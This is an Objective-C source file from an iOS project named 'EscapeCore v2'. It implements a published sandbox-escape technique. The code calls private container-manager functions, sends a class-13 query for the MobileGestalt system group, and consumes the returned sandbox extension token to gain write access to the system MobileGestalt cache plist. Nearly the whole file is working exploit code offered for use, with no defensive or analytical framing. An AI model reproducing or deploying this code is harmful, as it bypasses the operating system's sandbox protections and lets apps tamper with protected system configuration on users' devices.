//
//  mcm_gestalt.m
//  OGIOS — EscapeCore v2
//
//  Class-13 MobileContainerManager query for the MobileGestalt system group.
//  Technique published by 0xjohnnydev (MobileHouseArrest-PoC), also used by
//  Gester. Only the MobileGestalt cache directory is reachable this way.
//

#import "mcm_gestalt.h"

#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <xpc/xpc.h>

typedef void *(*OGQueryCreate)(void);
typedef void (*OGQuerySetClass)(void *, uint64_t);
typedef void (*OGQuerySetGroupIDs)(void *, xpc_object_t);
typedef void (*OGQuerySetFlags)(void *, uint64_t);
typedef void (*OGQuerySetPart)(void *, uint64_t);
typedef void *(*OGQuerySingleResult)(void *);
typedef void (*OGQueryFree)(void *);
typedef char *(*OGCopySandboxToken)(void *);
typedef int64_t (*OGConsumeExtension)(const char *);
typedef int (*OGReleaseExtension)(int64_t);

static NSString *const kOGMobileGestaltGroup = @"systemgroup.com.apple.mobilegestaltcache";
static const uint64_t kOGMobileGestaltFlags = 0x8100000000ULL;
static const uint64_t kOGMobileGestaltPart = 3; // Library/Caches

NSString *OGMobileGestaltCachePath(void) {
    return [[[@"/private/var/containers/Shared/SystemGroup"
               stringByAppendingPathComponent:kOGMobileGestaltGroup]
              stringByAppendingPathComponent:@"Library"]
             stringByAppendingPathComponent:@"Caches"];
}

NSString *OGMobileGestaltPlistPath(void) {
    return [OGMobileGestaltCachePath() stringByAppendingPathComponent:
        @"com.apple.MobileGestalt.plist"];
}

BOOL og_mg_writable(void) {
    int fd = open(OGMobileGestaltPlistPath().fileSystemRepresentation,
                  O_RDWR | O_CLOEXEC | O_NOFOLLOW);
    if (fd < 0) {
        return NO;
    }
    close(fd);
    return YES;
}

NSString *og_mg_error_text(int64_t code) {
    switch (code) {
        case -1: return @"invalid request";
        case -2: return @"container_query symbols missing";
        case -3: return @"class-13 query rejected";
        case -4: return @"no sandbox token issued";
        default: return [NSString stringWithFormat:@"unknown (%lld)", (long long)code];
    }
}

int64_t og_mg_grant(NSString *_Nullable *_Nullable error) {
    if (error) {
        *error = nil;
    }

    void *manager = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                           RTLD_NOW | RTLD_LOCAL);
    if (!manager) {
        if (error) *error = @"libsystem_containermanager not loadable";
        return -2;
    }

    OGQueryCreate create = (OGQueryCreate)dlsym(manager, "container_query_create");
    OGQuerySetClass setClass = (OGQuerySetClass)dlsym(manager, "container_query_set_class");
    OGQuerySetGroupIDs setGroupIDs =
        (OGQuerySetGroupIDs)dlsym(manager, "container_query_set_group_identifiers");
    OGQuerySetFlags setFlags =
        (OGQuerySetFlags)dlsym(manager, "container_query_operation_set_flags");
    OGQuerySetPart setPart = (OGQuerySetPart)dlsym(manager, "container_query_operation_set_part");
    OGQuerySingleResult single =
        (OGQuerySingleResult)dlsym(manager, "container_query_get_single_result");
    OGQueryFree freeQuery = (OGQueryFree)dlsym(manager, "container_query_free");
    OGCopySandboxToken copy = (OGCopySandboxToken)dlsym(manager, "container_copy_sandbox_token");
    OGConsumeExtension consume =
        (OGConsumeExtension)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");

    if (!create || !setClass || !setGroupIDs || !setFlags || !setPart ||
        !single || !freeQuery || !copy || !consume) {
        dlclose(manager);
        if (error) *error = @"container_query symbols missing";
        return -2;
    }

    void *query = create();
    if (!query) {
        dlclose(manager);
        if (error) *error = @"container_query_create returned NULL";
        return -1;
    }

    xpc_object_t group = xpc_string_create(kOGMobileGestaltGroup.UTF8String);
    if (!group) {
        freeQuery(query);
        dlclose(manager);
        if (error) *error = @"xpc_string_create failed";
        return -1;
    }

    setClass(query, 13);
    setGroupIDs(query, group);
    setFlags(query, kOGMobileGestaltFlags);
    setPart(query, kOGMobileGestaltPart);
#if !OS_OBJECT_USE_OBJC
    xpc_release(group);
#endif

    void *result = single(query);
    if (!result) {
        freeQuery(query);
        dlclose(manager);
        if (error) *error = @"class-13 query rejected";
        return -3;
    }

    char *token = copy(result);
    if (!token || token[0] == '\0') {
        if (token) {
            free(token);
        }
        freeQuery(query);
        dlclose(manager);
        if (error) *error = @"no sandbox token issued";
        return -4;
    }

    int64_t handle = consume(token);
    free(token);
    freeQuery(query);
    dlclose(manager);

    if (handle < 0) {
        if (error) *error = [NSString stringWithFormat:
            @"sandbox_extension_consume refused (errno %d)", errno];
        return -4;
    }
    return handle;
}

void og_mg_release(int64_t handle) {
    if (handle < 0) {
        return;
    }
    OGReleaseExtension release =
        (OGReleaseExtension)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release) {
        release(handle);
    }
}
